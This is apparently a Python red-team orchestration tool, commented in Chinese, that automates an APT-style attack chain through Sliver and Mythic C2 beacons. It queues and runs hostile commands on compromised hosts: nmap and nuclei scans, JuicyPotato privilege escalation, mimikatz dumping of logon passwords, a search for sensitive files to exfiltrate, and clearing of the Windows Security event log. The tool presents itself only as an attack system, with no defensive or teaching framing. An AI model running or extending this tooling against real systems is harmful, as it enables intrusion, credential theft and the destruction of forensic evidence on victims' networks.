#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🤖 Harpy RedOps - AI 自動化滲透司令部 v1.0
完全自動化的APT級紅隊攻擊系統
"""

import os
import sys
import json
import time
import random
import logging
import asyncio
import threading
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple, Any, Union
from dataclasses import dataclass, asdict
from enum import Enum
import requests
import sqlite3
import hashlib
import base64
import subprocess
import queue
import signal
from concurrent.futures import ThreadPoolExecutor, as_completed

# 配置日誌
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('harpy_automated_commander.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class MissionPhase(Enum):
    """任務階段枚舉"""
    PLANNING = "planning"                    # 任務規劃
    RECONNAISSANCE = "reconnaissance"        # 情報收集
    INITIAL_ACCESS = "initial_access"        # 初始入侵
    ESTABLISHMENT = "establishment"          # 建立據點
    PRIVILEGE_ESCALATION = "privilege_escalation"  # 權限提升
    LATERAL_MOVEMENT = "lateral_movement"   # 橫向移動
    DOMAIN_TAKEOVER = "domain_takeover"     # 域控奪取
    DATA_EXFILTRATION = "data_exfiltration" # 資料外洩
    CLEANUP = "cleanup"                     # 清理痕跡
    EXFILTRATION = "exfiltration"           # 最終撤離

class MissionStatus(Enum):
    """任務狀態枚舉"""
    PLANNING = "planning"
    IN_PROGRESS = "in_progress"
    PAUSED = "paused"
    COMPLETED = "completed"
    FAILED = "failed"
    ABORTED = "aborted"

class TargetType(Enum):
    """目標類型枚舉"""
    WEB_APPLICATION = "web_application"
    NETWORK_SERVICE = "network_service"
    ACTIVE_DIRECTORY = "active_directory"
    CLOUD_INFRASTRUCTURE = "cloud_infrastructure"
    ENDPOINT_DEVICE = "endpoint_device"
    DATABASE_SERVER = "database_server"
    FILE_SERVER = "file_server"
    DOMAIN_CONTROLLER = "domain_controller"

@dataclass
class MissionObjective:
    """任務目標數據類"""
    id: str
    name: str
    description: str
    target_type: TargetType
    priority: int
    success_criteria: List[str]
    estimated_duration: int  # 分鐘
    dependencies: List[str]
    status: str = "pending"

@dataclass
class AutomatedAction:
    """自動化動作數據類"""
    id: str
    name: str
    command: str
    target: str
    phase: MissionPhase
    priority: int
    success_probability: float
    stealth_level: str
    estimated_time: int
    dependencies: List[str]
    status: str = "pending"
    result: str = ""
    executed_at: Optional[datetime] = None

@dataclass
class MissionReport:
    """任務報告數據類"""
    mission_id: str
    start_time: datetime
    end_time: Optional[datetime]
    status: MissionStatus
    objectives_completed: int
    total_objectives: int
    actions_executed: int
    successful_actions: int
    failed_actions: int
    data_collected: List[str]
    compromised_hosts: List[str]
    final_status: str

class SliverController:
    """Sliver C2控制器"""
    
    def __init__(self, server_url: str, api_token: str):
        self.server_url = server_url
        self.api_token = api_token
        self.session = requests.Session()
        self.session.headers.update({
            'Authorization': f'Bearer {api_token}',
            'Content-Type': 'application/json'
        })
        self.beacons = {}
        self.sessions = {}
        
        logger.info("🕰️ Sliver C2控制器初始化完成")
    
    def get_beacons(self) -> List[Dict]:
        """獲取所有beacon"""
        try:
            response = self.session.get(f"{self.server_url}/api/v1/beacons")
            if response.status_code == 200:
                self.beacons = {b['id']: b for b in response.json()}
                return response.json()
            else:
                logger.error(f"❌ 獲取beacon失敗: {response.status_code}")
                return []
        except Exception as e:
            logger.error(f"❌ 獲取beacon異常: {e}")
            return []
    
    def execute_command(self, beacon_id: str, command: str) -> Dict:
        """在指定beacon上執行命令"""
        try:
            payload = {
                'beacon_id': beacon_id,
                'command': command
            }
            response = self.session.post(f"{self.server_url}/api/v1/beacons/{beacon_id}/execute", json=payload)
            if response.status_code == 200:
                return response.json()
            else:
                logger.error(f"❌ 執行命令失敗: {response.status_code}")
                return {'success': False, 'error': f'HTTP {response.status_code}'}
        except Exception as e:
            logger.error(f"❌ 執行命令異常: {e}")
            return {'success': False, 'error': str(e)}
    
    def upload_file(self, beacon_id: str, file_path: str, remote_path: str) -> Dict:
        """上傳文件到目標"""
        try:
            with open(file_path, 'rb') as f:
                files = {'file': f}
                data = {'remote_path': remote_path}
                response = self.session.post(f"{self.server_url}/api/v1/beacons/{beacon_id}/upload", files=files, data=data)
                if response.status_code == 200:
                    return response.json()
                else:
                    return {'success': False, 'error': f'HTTP {response.status_code}'}
        except Exception as e:
            logger.error(f"❌ 文件上傳失敗: {e}")
            return {'success': False, 'error': str(e)}
    
    def download_file(self, beacon_id: str, remote_path: str, local_path: str) -> Dict:
        """從目標下載文件"""
        try:
            response = self.session.get(f"{self.server_url}/api/v1/beacons/{beacon_id}/download", params={'path': remote_path})
            if response.status_code == 200:
                with open(local_path, 'wb') as f:
                    f.write(response.content)
                return {'success': True, 'local_path': local_path}
            else:
                return {'success': False, 'error': f'HTTP {response.status_code}'}
        except Exception as e:
            logger.error(f"❌ 文件下載失敗: {e}")
            return {'success': False, 'error': str(e)}

class MythicController:
    """Mythic C2控制器"""
    
    def __init__(self, server_url: str, api_token: str):
        self.server_url = server_url
        self.api_token = api_token
        self.session = requests.Session()
        self.session.headers.update({
            'Authorization': f'Bearer {api_token}',
            'Content-Type': 'application/json'
        })
        self.agents = {}
        
        logger.info("🔮 Mythic C2控制器初始化完成")
    
    def get_agents(self) -> List[Dict]:
        """獲取所有agent"""
        try:
            response = self.session.get(f"{self.server_url}/api/v1/agents")
            if response.status_code == 200:
                self.agents = {a['id']: a for a in response.json()}
                return response.json()
            else:
                logger.error(f"❌ 獲取agent失敗: {response.status_code}")
                return []
        except Exception as e:
            logger.error(f"❌ 獲取agent異常: {e}")
            return []
    
    def execute_task(self, agent_id: str, command: str, parameters: Dict = None) -> Dict:
        """在指定agent上執行任務"""
        try:
            payload = {
                'command': command,
                'parameters': parameters or {}
            }
            response = self.session.post(f"{self.server_url}/api/v1/agents/{agent_id}/tasks", json=payload)
            if response.status_code == 200:
                return response.json()
            else:
                return {'success': False, 'error': f'HTTP {response.status_code}'}
        except Exception as e:
            logger.error(f"❌ 執行任務失敗: {e}")
            return {'success': False, 'error': str(e)}

class AIStrategicEngine:
    """AI戰略引擎"""
    
    def __init__(self):
        self.strategy_memory = []
        self.success_patterns = []
        self.failure_patterns = []
        self.adaptation_rules = {}
        self.load_strategic_knowledge()
        
        logger.info("🧠 AI戰略引擎初始化完成")
    
    def load_strategic_knowledge(self):
        """載入戰略知識庫"""
        self.strategic_knowledge = {
            'privilege_escalation': {
                'windows': ['juicy_potato', 'print_spoofer', 'rogue_potato', 'sweet_potato'],
                'linux': ['sudo_abuse', 'suid_binaries', 'capabilities', 'kernel_exploits'],
                'success_rate': {'windows': 0.7, 'linux': 0.6}
            },
            'lateral_movement': {
                'windows': ['psexec', 'wmi', 'smb', 'rdp', 'winrm'],
                'linux': ['ssh', 'scp', 'rsync', 'nfs', 'docker'],
                'success_rate': {'windows': 0.6, 'linux': 0.5}
            },
            'persistence': {
                'windows': ['registry', 'scheduled_tasks', 'wmi_events', 'startup_folder'],
                'linux': ['crontab', 'systemd', 'rc_local', 'profile_scripts'],
                'success_rate': {'windows': 0.8, 'linux': 0.7}
            }
        }
    
    def analyze_environment(self, target_info: Dict) -> Dict:
        """分析目標環境並生成戰略建議"""
        analysis = {
            'os_type': self._detect_os(target_info),
            'security_level': self._assess_security(target_info),
            'attack_surface': self._identify_attack_surface(target_info),
            'recommended_approach': self._generate_approach(target_info),
            'risk_assessment': self._assess_risk(target_info)
        }
        
        logger.info(f"🔍 環境分析完成: {analysis['os_type']} - 安全等級: {analysis['security_level']}")
        return analysis
    
    def _detect_os(self, target_info: Dict) -> str:
        """檢測操作系統類型"""
        if 'windows' in target_info.get('os_version', '').lower():
            return 'windows'
        elif 'linux' in target_info.get('os_version', '').lower():
            return 'linux'
        else:
            return 'unknown'
    
    def _assess_security(self, target_info: Dict) -> str:
        """評估安全等級"""
        security_score = 0
        
        if target_info.get('av_status') == 'Running':
            security_score += 2
        if target_info.get('edr_status') == 'Running':
            security_score += 3
        if target_info.get('firewall_status') == 'Active':
            security_score += 2
        
        if security_score >= 6:
            return 'high'
        elif security_score >= 3:
            return 'medium'
        else:
            return 'low'
    
    def _identify_attack_surface(self, target_info: Dict) -> List[str]:
        """識別攻擊面"""
        attack_surface = []
        
        if target_info.get('open_ports'):
            attack_surface.extend(['network_services', 'port_scanning'])
        
        if target_info.get('web_services'):
            attack_surface.extend(['web_application', 'api_endpoints'])
        
        if target_info.get('database_services'):
            attack_surface.extend(['database', 'sql_injection'])
        
        if target_info.get('file_shares'):
            attack_surface.extend(['file_access', 'data_exfiltration'])
        
        return attack_surface
    
    def _generate_approach(self, target_info: Dict) -> Dict:
        """生成攻擊方法"""
        os_type = self._detect_os(target_info)
        security_level = self._assess_security(target_info)
        
        approach = {
            'initial_vector': self._select_initial_vector(target_info),
            'escalation_method': self._select_escalation_method(os_type, security_level),
            'movement_strategy': self._select_movement_strategy(os_type, security_level),
            'persistence_technique': self._select_persistence_technique(os_type, security_level)
        }
        
        return approach
    
    def _select_initial_vector(self, target_info: Dict) -> str:
        """選擇初始攻擊向量"""
        if target_info.get('web_services'):
            return 'web_exploitation'
        elif target_info.get('open_ports'):
            return 'service_exploitation'
        elif target_info.get('user_credentials'):
            return 'credential_abuse'
        else:
            return 'social_engineering'
    
    def _select_escalation_method(self, os_type: str, security_level: str) -> str:
        """選擇權限提升方法"""
        if security_level == 'high':
            return 'stealth_escalation'
        elif os_type == 'windows':
            return 'windows_escalation'
        else:
            return 'linux_escalation'
    
    def _select_movement_strategy(self, os_type: str, security_level: str) -> str:
        """選擇橫向移動策略"""
        if security_level == 'high':
            return 'covert_movement'
        elif os_type == 'windows':
            return 'windows_movement'
        else:
            return 'linux_movement'
    
    def _select_persistence_technique(self, os_type: str, security_level: str) -> str:
        """選擇持久化技術"""
        if security_level == 'high':
            return 'stealth_persistence'
        elif os_type == 'windows':
            return 'windows_persistence'
        else:
            return 'linux_persistence'
    
    def _assess_risk(self, target_info: Dict) -> Dict:
        """評估攻擊風險"""
        risk_factors = []
        risk_score = 0
        
        if target_info.get('av_status') == 'Running':
            risk_factors.append('antivirus_detection')
            risk_score += 0.3
        
        if target_info.get('edr_status') == 'Running':
            risk_factors.append('edr_monitoring')
            risk_score += 0.4
        
        if target_info.get('network_monitoring'):
            risk_factors.append('network_monitoring')
            risk_score += 0.2
        
        if target_info.get('user_activity_monitoring'):
            risk_factors.append('user_monitoring')
            risk_score += 0.1
        
        return {
            'risk_score': min(risk_score, 1.0),
            'risk_factors': risk_factors,
            'recommendation': 'high_stealth' if risk_score > 0.5 else 'standard_stealth'
        }

class AutomatedMissionController:
    """自動化任務控制器"""
    
    def __init__(self, mission_config: Dict):
        self.mission_config = mission_config
        self.mission_id = self._generate_mission_id()
        self.current_phase = MissionPhase.PLANNING
        self.mission_status = MissionStatus.PLANNING
        self.objectives = []
        self.actions = []
        self.execution_queue = queue.Queue()
        self.results_queue = queue.Queue()
        self.mission_start_time = None
        self.mission_end_time = None
        
        # 初始化控制器
        self.sliver_controller = None
        self.mythic_controller = None
        self.ai_engine = AIStrategicEngine()
        
        # 執行器
        self.executor = ThreadPoolExecutor(max_workers=5)
        self.running = False
        
        # 載入任務配置
        self._load_mission_config()
        
        logger.info(f"🎯 自動化任務控制器初始化完成 - 任務ID: {self.mission_id}")
    
    def _generate_mission_id(self) -> str:
        """生成任務ID"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        random_suffix = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ', k=4))
        return f"MISSION_{timestamp}_{random_suffix}"
    
    def _load_mission_config(self):
        """載入任務配置"""
        try:
            # 載入Sliver配置
            if 'sliver' in self.mission_config:
                self.sliver_controller = SliverController(
                    self.mission_config['sliver']['server_url'],
                    self.mission_config['sliver']['api_token']
                )
            
            # 載入Mythic配置
            if 'mythic' in self.mission_config:
                self.mythic_controller = MythicController(
                    self.mission_config['mythic']['server_url'],
                    self.mission_config['mythic']['api_token']
                )
            
            # 載入任務目標
            for obj in self.mission_config.get('objectives', []):
                objective = MissionObjective(**obj)
                self.objectives.append(objective)
            
            logger.info(f"✅ 載入 {len(self.objectives)} 個任務目標")
            
        except Exception as e:
            logger.error(f"❌ 載入任務配置失敗: {e}")
    
    def start_mission(self):
        """開始任務"""
        try:
            logger.info(f"🚀 開始執行任務: {self.mission_id}")
            self.mission_start_time = datetime.now()
            self.mission_status = MissionStatus.IN_PROGRESS
            self.running = True
            
            # 啟動執行循環
            self._start_execution_loop()
            
            # 開始任務流程
            self._execute_mission_flow()
            
        except Exception as e:
            logger.error(f"❌ 啟動任務失敗: {e}")
            self.mission_status = MissionStatus.FAILED
    
    def _start_execution_loop(self):
        """啟動執行循環"""
        def execution_worker():
            while self.running:
                try:
                    if not self.execution_queue.empty():
                        action = self.execution_queue.get()
                        result = self._execute_action(action)
                        self.results_queue.put((action, result))
                        self.execution_queue.task_done()
                    else:
                        time.sleep(1)
                except Exception as e:
                    logger.error(f"❌ 執行循環錯誤: {e}")
                    time.sleep(5)
        
        execution_thread = threading.Thread(target=execution_worker, daemon=True)
        execution_thread.start()
        logger.info("🔄 執行循環已啟動")
    
    def _execute_mission_flow(self):
        """執行任務流程"""
        try:
            # 階段1: 情報收集
            self._execute_phase(MissionPhase.RECONNAISSANCE)
            
            # 階段2: 初始入侵
            self._execute_phase(MissionPhase.INITIAL_ACCESS)
            
            # 階段3: 建立據點
            self._execute_phase(MissionPhase.ESTABLISHMENT)
            
            # 階段4: 權限提升
            self._execute_phase(MissionPhase.PRIVILEGE_ESCALATION)
            
            # 階段5: 橫向移動
            self._execute_phase(MissionPhase.LATERAL_MOVEMENT)
            
            # 階段6: 域控奪取
            self._execute_phase(MissionPhase.DOMAIN_TAKEOVER)
            
            # 階段7: 資料外洩
            self._execute_phase(MissionPhase.DATA_EXFILTRATION)
            
            # 階段8: 清理痕跡
            self._execute_phase(MissionPhase.CLEANUP)
            
            # 階段9: 最終撤離
            self._execute_phase(MissionPhase.EXFILTRATION)
            
            # 完成任務
            self._complete_mission()
            
        except Exception as e:
            logger.error(f"❌ 任務流程執行失敗: {e}")
            self.mission_status = MissionStatus.FAILED
    
    def _execute_phase(self, phase: MissionPhase):
        """執行特定階段"""
        logger.info(f"🔄 開始執行階段: {phase.value}")
        self.current_phase = phase
        
        # 獲取該階段的目標
        phase_objectives = [obj for obj in self.objectives if obj.status == "pending"]
        
        for objective in phase_objectives:
            if not self.running:
                break
            
            logger.info(f"🎯 執行目標: {objective.name}")
            
            # 生成該目標的自動化動作
            actions = self._generate_phase_actions(phase, objective)
            
            # 執行動作
            for action in actions:
                if not self.running:
                    break
                
                logger.info(f"⚡ 執行動作: {action.name}")
                self.execution_queue.put(action)
                
                # 等待動作完成
                while True:
                    if not self.results_queue.empty():
                        action_result, result = self.results_queue.get()
                        if action_result.id == action.id:
                            self._process_action_result(action_result, result)
                            break
                    time.sleep(1)
            
            # 標記目標完成
            objective.status = "completed"
            logger.info(f"✅ 目標完成: {objective.name}")
        
        logger.info(f"✅ 階段完成: {phase.value}")
    
    def _generate_phase_actions(self, phase: MissionPhase, objective: MissionObjective) -> List[AutomatedAction]:
        """生成階段動作"""
        actions = []
        
        if phase == MissionPhase.RECONNAISSANCE:
            actions.extend(self._generate_recon_actions(objective))
        elif phase == MissionPhase.INITIAL_ACCESS:
            actions.extend(self._generate_initial_access_actions(objective))
        elif phase == MissionPhase.PRIVILEGE_ESCALATION:
            actions.extend(self._generate_escalation_actions(objective))
        elif phase == MissionPhase.LATERAL_MOVEMENT:
            actions.extend(self._generate_lateral_movement_actions(objective))
        elif phase == MissionPhase.DATA_EXFILTRATION:
            actions.extend(self._generate_exfiltration_actions(objective))
        elif phase == MissionPhase.CLEANUP:
            actions.extend(self._generate_cleanup_actions(objective))
        
        return actions
    
    def _generate_recon_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成情報收集動作"""
        actions = []
        
        # 端口掃描
        actions.append(AutomatedAction(
            id=f"recon_{objective.id}_port_scan",
            name="端口掃描",
            command="nmap -sS -sV -p- {target}",
            target=objective.id,
            phase=MissionPhase.RECONNAISSANCE,
            priority=1,
            success_probability=0.9,
            stealth_level="high",
            estimated_time=300,
            dependencies=[]
        ))
        
        # 服務枚舉
        actions.append(AutomatedAction(
            id=f"recon_{objective.id}_service_enum",
            name="服務枚舉",
            command="Get-Service | Where-Object {$_.Status -eq 'Running'}",
            target=objective.id,
            phase=MissionPhase.RECONNAISSANCE,
            priority=2,
            success_probability=0.8,
            stealth_level="high",
            estimated_time=120,
            dependencies=[f"recon_{objective.id}_port_scan"]
        ))
        
        return actions
    
    def _generate_initial_access_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成初始入侵動作"""
        actions = []
        
        # 嘗試常見漏洞
        actions.append(AutomatedAction(
            id=f"access_{objective.id}_vulnerability_scan",
            name="漏洞掃描",
            command="nuclei -u {target} -t common",
            target=objective.id,
            phase=MissionPhase.INITIAL_ACCESS,
            priority=1,
            success_probability=0.6,
            stealth_level="medium",
            estimated_time=600,
            dependencies=[]
        ))
        
        return actions
    
    def _generate_escalation_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成權限提升動作"""
        actions = []
        
        # Windows提權
        actions.append(AutomatedAction(
            id=f"escalation_{objective.id}_windows_escalation",
            name="Windows權限提升",
            command="juicy_potato.exe -l 1337 -p cmd.exe -a \"/c whoami\"",
            target=objective.id,
            phase=MissionPhase.PRIVILEGE_ESCALATION,
            priority=1,
            success_probability=0.7,
            stealth_level="medium",
            estimated_time=300,
            dependencies=[]
        ))
        
        return actions
    
    def _generate_lateral_movement_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成橫向移動動作"""
        actions = []
        
        # 憑證枚舉
        actions.append(AutomatedAction(
            id=f"lateral_{objective.id}_credential_enum",
            name="憑證枚舉",
            command="mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"",
            target=objective.id,
            phase=MissionPhase.LATERAL_MOVEMENT,
            priority=1,
            success_probability=0.8,
            stealth_level="low",
            estimated_time=180,
            dependencies=[]
        ))
        
        return actions
    
    def _generate_exfiltration_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成資料外洩動作"""
        actions = []
        
        # 文件搜索
        actions.append(AutomatedAction(
            id=f"exfil_{objective.id}_file_search",
            name="敏感文件搜索",
            command="Get-ChildItem -Path C:\\ -Recurse -Include *.txt,*.doc,*.pdf -ErrorAction SilentlyContinue | Select-Object FullName,Length | Sort-Object Length -Descending | Select-Object -First 100",
            target=objective.id,
            phase=MissionPhase.DATA_EXFILTRATION,
            priority=1,
            success_probability=0.9,
            stealth_level="medium",
            estimated_time=900,
            dependencies=[]
        ))
        
        return actions
    
    def _generate_cleanup_actions(self, objective: MissionObjective) -> List[AutomatedAction]:
        """生成清理動作"""
        actions = []
        
        # 日誌清理
        actions.append(AutomatedAction(
            id=f"cleanup_{objective.id}_log_cleanup",
            name="日誌清理",
            command="wevtutil cl Security",
            target=objective.id,
            phase=MissionPhase.CLEANUP,
            priority=1,
            success_probability=0.8,
            stealth_level="high",
            estimated_time=120,
            dependencies=[]
        ))
        
        return actions
    
    def _execute_action(self, action: AutomatedAction) -> Dict:
        """執行單個動作"""
        try:
            logger.info(f"⚡ 執行動作: {action.name}")
            action.executed_at = datetime.now()
            action.status = "executing"
            
            # 根據目標類型選擇執行方式
            if self.sliver_controller:
                # 使用Sliver執行
                result = self._execute_with_sliver(action)
            elif self.mythic_controller:
                # 使用Mythic執行
                result = self._execute_with_mythic(action)
            else:
                # 本地模擬執行
                result = self._execute_locally(action)
            
            action.status = "completed" if result.get('success') else "failed"
            action.result = str(result)
            
            return result
            
        except Exception as e:
            logger.error(f"❌ 執行動作失敗: {e}")
            action.status = "failed"
            action.result = str(e)
            return {'success': False, 'error': str(e)}
    
    def _execute_with_sliver(self, action: AutomatedAction) -> Dict:
        """使用Sliver執行動作"""
        try:
            # 獲取可用的beacon
            beacons = self.sliver_controller.get_beacons()
            if not beacons:
                return {'success': False, 'error': 'No available beacons'}
            
            # 選擇第一個beacon執行
            beacon_id = beacons[0]['id']
            result = self.sliver_controller.execute_command(beacon_id, action.command)
            
            return result
            
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def _execute_with_mythic(self, action: AutomatedAction) -> Dict:
        """使用Mythic執行動作"""
        try:
            # 獲取可用的agent
            agents = self.mythic_controller.get_agents()
            if not agents:
                return {'success': False, 'error': 'No available agents'}
            
            # 選擇第一個agent執行
            agent_id = agents[0]['id']
            result = self.mythic_controller.execute_task(agent_id, action.command)
            
            return result
            
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def _execute_locally(self, action: AutomatedAction) -> Dict:
        """本地模擬執行動作"""
        try:
            # 模擬執行時間
            time.sleep(action.estimated_time / 100)  # 加速模擬
            
            # 根據動作類型返回模擬結果
            if "scan" in action.name.lower():
                return {
                    'success': True,
                    'result': f'Simulated scan result for {action.target}',
                    'data': {
                        'open_ports': [80, 443, 22, 3389],
                        'services': ['HTTP', 'HTTPS', 'SSH', 'RDP']
                    }
                }
            elif "escalation" in action.name.lower():
                return {
                    'success': random.random() > 0.3,  # 70%成功率
                    'result': 'Simulated privilege escalation result'
                }
            else:
                return {
                    'success': True,
                    'result': f'Simulated execution of {action.name}'
                }
                
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def _process_action_result(self, action: AutomatedAction, result: Dict):
        """處理動作執行結果"""
        try:
            if result.get('success'):
                logger.info(f"✅ 動作成功: {action.name}")
                
                # 根據結果調整後續策略
                self._adapt_strategy(action, result)
                
                # 記錄成功模式
                self.ai_engine.success_patterns.append({
                    'action': action.name,
                    'target': action.target,
                    'phase': action.phase.value,
                    'result': result
                })
                
            else:
                logger.warning(f"⚠️ 動作失敗: {action.name} - {result.get('error', 'Unknown error')}")
                
                # 記錄失敗模式
                self.ai_engine.failure_patterns.append({
                    'action': action.name,
                    'target': action.target,
                    'phase': action.phase.value,
                    'error': result.get('error', 'Unknown error')
                })
                
                # 嘗試調整策略
                self._adapt_strategy(action, result)
                
        except Exception as e:
            logger.error(f"❌ 處理動作結果失敗: {e}")
    
    def _adapt_strategy(self, action: AutomatedAction, result: Dict):
        """根據結果調整策略"""
        try:
            # 分析結果並調整後續動作
            if not result.get('success'):
                # 失敗時降低相關動作的成功概率
                for future_action in self.actions:
                    if (future_action.phase == action.phase and 
                        future_action.target == action.target):
                        future_action.success_probability *= 0.8
                        logger.info(f"🔄 調整動作 {future_action.name} 成功概率為 {future_action.success_probability:.2f}")
            
            # 更新AI引擎的適應規則
            self.ai_engine.adaptation_rules[action.name] = {
                'success_rate': result.get('success', False),
                'execution_time': (datetime.now() - action.executed_at).total_seconds() if action.executed_at else 0,
                'timestamp': datetime.now().isoformat()
            }
            
        except Exception as e:
            logger.error(f"❌ 調整策略失敗: {e}")
    
    def _complete_mission(self):
        """完成任務"""
        try:
            logger.info(f"🎉 任務完成: {self.mission_id}")
            self.mission_end_time = datetime.now()
            self.mission_status = MissionStatus.COMPLETED
            self.running = False
            
            # 生成任務報告
            report = self._generate_mission_report()
            
            # 保存報告
            self._save_mission_report(report)
            
            logger.info("📊 任務報告已生成")
            
        except Exception as e:
            logger.error(f"❌ 完成任務失敗: {e}")
    
    def _generate_mission_report(self) -> MissionReport:
        """生成任務報告"""
        completed_objectives = len([obj for obj in self.objectives if obj.status == "completed"])
        successful_actions = len([action for action in self.actions if action.status == "completed"])
        failed_actions = len([action for action in self.actions if action.status == "failed"])
        
        report = MissionReport(
            mission_id=self.mission_id,
            start_time=self.mission_start_time,
            end_time=self.mission_end_time,
            status=self.mission_status,
            objectives_completed=completed_objectives,
            total_objectives=len(self.objectives),
            actions_executed=len(self.actions),
            successful_actions=successful_actions,
            failed_actions=failed_actions,
            data_collected=self._get_collected_data(),
            compromised_hosts=self._get_compromised_hosts(),
            final_status="SUCCESS" if self.mission_status == MissionStatus.COMPLETED else "FAILED"
        )
        
        return report
    
    def _get_collected_data(self) -> List[str]:
        """獲取收集的數據"""
        collected_data = []
        
        for action in self.actions:
            if action.status == "completed" and action.result:
                if "scan" in action.name.lower():
                    collected_data.append(f"Network scan results from {action.target}")
                elif "escalation" in action.name.lower():
                    collected_data.append(f"Privilege escalation on {action.target}")
                elif "exfil" in action.name.lower():
                    collected_data.append(f"Data exfiltration from {action.target}")
        
        return collected_data
    
    def _get_compromised_hosts(self) -> List[str]:
        """獲取被攻破的主機"""
        compromised_hosts = []
        
        for action in self.actions:
            if (action.status == "completed" and 
                action.result and 
                "success" in action.result.lower()):
                compromised_hosts.append(action.target)
        
        return list(set(compromised_hosts))
    
    def _save_mission_report(self, report: MissionReport):
        """保存任務報告"""
        try:
            report_file = f"mission_report_{self.mission_id}.json"
            with open(report_file, 'w', encoding='utf-8') as f:
                json.dump(asdict(report), f, indent=2, ensure_ascii=False, default=str)
            
            logger.info(f"📄 任務報告已保存到: {report_file}")
            
        except Exception as e:
            logger.error(f"❌ 保存任務報告失敗: {e}")
    
    def pause_mission(self):
        """暫停任務"""
        logger.info("⏸️ 任務已暫停")
        self.mission_status = MissionStatus.PAUSED
        self.running = False
    
    def resume_mission(self):
        """恢復任務"""
        logger.info("▶️ 任務已恢復")
        self.mission_status = MissionStatus.IN_PROGRESS
        self.running = True
        self._start_execution_loop()
    
    def abort_mission(self):
        """中止任務"""
        logger.info("⏹️ 任務已中止")
        self.mission_status = MissionStatus.ABORTED
        self.running = False
    
    def get_mission_status(self) -> Dict:
        """獲取任務狀態"""
        return {
            'mission_id': self.mission_id,
            'status': self.mission_status.value,
            'current_phase': self.current_phase.value,
            'objectives_completed': len([obj for obj in self.objectives if obj.status == "completed"]),
            'total_objectives': len(self.objectives),
            'actions_executed': len([action for action in self.actions if action.status in ["completed", "failed"]]),
            'running': self.running
        }

def main():
    """主函數"""
    try:
        # 示例任務配置
        mission_config = {
            'sliver': {
                'server_url': 'http://localhost:8888',
                'api_token': 'your-sliver-token'
            },
            'mythic': {
                'server_url': 'http://localhost:7443',
                'api_token': 'your-mythic-token'
            },
            'objectives': [
                {
                    'id': 'obj_001',
                    'name': '網路情報收集',
                    'description': '收集目標網路的基本信息',
                    'target_type': TargetType.NETWORK_SERVICE,
                    'priority': 1,
                    'success_criteria': ['完成端口掃描', '識別開放服務'],
                    'estimated_duration': 30,
                    'dependencies': []
                },
                {
                    'id': 'obj_002',
                    'name': 'Web應用滲透',
                    'description': '滲透目標Web應用',
                    'target_type': TargetType.WEB_APPLICATION,
                    'priority': 2,
                    'success_criteria': ['獲得初始訪問', '建立持久化'],
                    'estimated_duration': 60,
                    'dependencies': ['obj_001']
                }
            ]
        }
        
        # 創建任務控制器
        mission_controller = AutomatedMissionController(mission_config)
        
        # 顯示任務信息
        print(f"\n🎯 AI自動化滲透司令部")
        print(f"📋 任務ID: {mission_controller.mission_id}")
        print(f"🎯 目標數量: {len(mission_controller.objectives)}")
        print(f"🔄 當前階段: {mission_controller.current_phase.value}")
        print(f"📊 任務狀態: {mission_controller.mission_status.value}")
        
        # 詢問是否開始任務
        user_input = input("\n🚀 是否開始執行自動化滲透任務？(y/n): ")
        
        if user_input.lower() == 'y':
            # 開始任務
            mission_controller.start_mission()
            
            # 監控任務進度
            while mission_controller.running:
                status = mission_controller.get_mission_status()
                print(f"\r🔄 任務進度: {status['objectives_completed']}/{status['total_objectives']} 目標完成, "
                      f"階段: {status['current_phase']}", end='')
                time.sleep(5)
            
            print(f"\n✅ 任務完成！狀態: {mission_controller.mission_status.value}")
            
        else:
            print("⏹️ 任務已取消")
        
    except KeyboardInterrupt:
        print("\n⏹️ 用戶中斷")
    except Exception as e:
        logger.error(f"❌ 主程序執行失敗: {e}")

if __name__ == "__main__":
    main()
